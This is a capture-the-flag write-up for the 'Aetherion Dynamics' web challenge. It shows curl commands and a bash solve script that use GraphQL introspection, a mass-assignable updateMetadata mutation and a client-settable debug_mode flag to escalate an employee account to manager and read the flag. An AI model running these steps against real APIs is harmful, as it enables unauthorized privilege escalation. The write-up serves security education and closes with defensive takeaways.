# Aetherion Dynamics

- **Category:** web
- **Points:** 296 (1 solve)
- **Author:** K Teja

## Challenge

> Congratulations, you're hired. Day one at Aetherion Dynamics comes with a lanyard, a laptop and an EMPLOYEE badge on the company's shiny internal API. The company's real secret is strictly for managers, and nobody is promoting the new hire any time soon.
>
> The platform team shipped that API in a hurry last quarter, and the break-room rumour is that not every developer cleaned up after themselves before going home. Zero-trust security, they said. Find out how far an ordinary employee can really get.
>
> http://34.14.161.157:8083
>
> Flag format: `Shaastra{...}`

No files were provided for this challenge — only the target URL `http://34.14.161.157:8083`, which serves a Flask/Werkzeug application.

## TL;DR

The application exposes a single `/graphql` endpoint with introspection enabled. The schema includes a managers-only `companySecret` query and a `promoteToManager` mutation that is gated on "Manager role OR Debug Mode". The `updateMetadata` mutation is mass-assignable, and its error message leaks the allowed keys, including `debug_mode`. Setting `debug_mode: true` satisfies the debug condition, so `promoteToManager` succeeds and `companySecret` then returns the flag.

## Solution

### 1. Recon

A quick look at the root response confirms a Flask/Werkzeug backend that issues a signed `session` cookie. Fuzzing for additional routes shows that the only non-landing endpoint is `/graphql`, which returns `400` to a plain `GET` (a GraphQL endpoint expecting a query).

![step](img/01-recon.png)

```bash
curl -i http://34.14.161.157:8083/
# only non-404 route discovered beyond the landing page:
#   400  /graphql
```

### 2. Schema introspection

Introspection is left enabled, so the entire schema can be dumped. The `Query` and `Mutation` types reveal the attack surface: a `companySecret` query, plus `updateMetadata(metadataJson!)` and `promoteToManager` mutations.

![step](img/02-schema.png)

```bash
curl -s http://34.14.161.157:8083/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"query{__schema{queryType{name} mutationType{name} types{name kind fields{name args{name type{name kind ofType{name kind}}} type{name kind ofType{name kind ofType{name}}}}}}}"}'
```

Query fields: `me, companySecret, debugSqlQuery, internalLogViewer, adminPanelConfig(token), serverTime, listActiveSessions, systemVersion`
Mutation fields: `updateMetadata(metadataJson!), promoteToManager, resetPassword, uploadAvatar, legacyLogin(username,password)`

### 3. Enumerate the interesting fields

The default identity is `guest_employee` with role `EMPLOYEE`. The two fields worth attacking are `companySecret` (the managers-only secret) and `promoteToManager` (which elevates the current account, but only when the caller is already a Manager or has Debug Mode enabled). As an ordinary employee, neither is reachable yet — a privilege-escalation path is required.

![step](img/03-enum.png)

```bash
# identity and the target fields
curl -s http://34.14.161.157:8083/graphql -H 'Content-Type: application/json' \
  -d '{"query":"query { me }"}'
curl -s http://34.14.161.157:8083/graphql -H 'Content-Type: application/json' \
  -d '{"query":"query { companySecret }"}'
curl -s http://34.14.161.157:8083/graphql -H 'Content-Type: application/json' \
  -d '{"query":"mutation { promoteToManager { newRole } }"}'
```

### 4. Mass-assignment: the error message leaks the allowed keys

The obvious move is to set the account `role` directly through `updateMetadata`. That is rejected, but the error is far too helpful: it discloses exactly which configuration keys the mutation accepts, including `debug_mode`.

![step](img/04-metadata-leak.png)

```bash
curl -s http://34.14.161.157:8083/graphql -H 'Content-Type: application/json' \
  -d '{"query":"mutation { updateMetadata(metadataJson:\"{\\\"role\\\":\\\"MANAGER\\\"}\") { ok } }"}'
# {"errors":[{"message":"Invalid Config Key: 'role'. Allowed keys are:
#  ['theme', 'notifications', 'debug_mode']"}],"data":{"updateMetadata":null}}
```

### 5. Exploit the debug-mode backdoor

`debug_mode` is an allowed metadata key, and `promoteToManager` treats Debug Mode as equivalent to Manager authority. Enabling it via the mass-assignable `updateMetadata`, then calling `promoteToManager`, elevates the `guest_employee` account to `MANAGER`.

![step](img/05-exploit.png)

```bash
# 1. enable debug_mode via the mass-assignable metadata
curl -s http://34.14.161.157:8083/graphql -H 'Content-Type: application/json' \
  -d '{"query":"mutation { updateMetadata(metadataJson:\"{\\\"debug_mode\\\":true}\") { ok } }"}'
# {"data":{"updateMetadata":{"ok":true}}}

# 2. promoteToManager now allowed ("Manager or Debug Mode")
curl -s http://34.14.161.157:8083/graphql -H 'Content-Type: application/json' \
  -d '{"query":"mutation { promoteToManager { newRole } }"}'
# {"data":{"promoteToManager":{"newRole":"MANAGER"}}}
```

### 6. Read the managers-only secret

With the account now a Manager, `companySecret` returns the flag.

![step](img/06-flag.png)

```bash
curl -s http://34.14.161.157:8083/graphql -H 'Content-Type: application/json' \
  -d '{"query":"query { companySecret }"}'
# {"data":{"companySecret":"Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}"}}
```

## Exploit / solve script

```bash
#!/usr/bin/env bash
# Aetherion Dynamics - GraphQL mass-assignment / debug-mode privilege escalation
set -euo pipefail

BASE="http://34.14.161.157:8083/graphql"
COOKIES="$(mktemp)"

gql() {
  # keep the session cookie across requests so the metadata change persists
  curl -s -b "$COOKIES" -c "$COOKIES" "$BASE" \
    -H 'Content-Type: application/json' \
    -d "{\"query\":\"$1\"}"
}

echo "[*] 1. Enable debug_mode via the mass-assignable updateMetadata mutation"
gql 'mutation { updateMetadata(metadataJson:\"{\\\"debug_mode\\\":true}\") { ok } }'
echo

echo "[*] 2. Promote to manager (Debug Mode satisfies the authz check)"
gql 'mutation { promoteToManager { newRole } }'
echo

echo "[*] 3. Read the managers-only company secret"
gql 'query { companySecret }'
echo

rm -f "$COOKIES"
```

## Flag

```
Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}
```

## Takeaways

- **GraphQL introspection exposure.** Leaving introspection enabled in production hands an attacker the complete schema — every query, mutation, and argument — turning blind probing into a guided tour of the attack surface. Disable introspection outside development.
- **Mass assignment and overly-informative errors.** `updateMetadata` accepted a raw JSON blob and let the client influence privileged state. Worse, its validation error enumerated the exact allowed keys (`theme`, `notifications`, `debug_mode`), pointing straight at the backdoor. Validate against an explicit allowlist and never echo internal field names or accepted keys back to the client.
- **Debug-mode backdoor bypassing authorization.** Treating a client-settable "Debug Mode" flag as equivalent to a Manager role collapsed the authorization model entirely. Debug or feature flags must never be a substitute for a real authorization check, and must never be writable by the very principal they privilege.
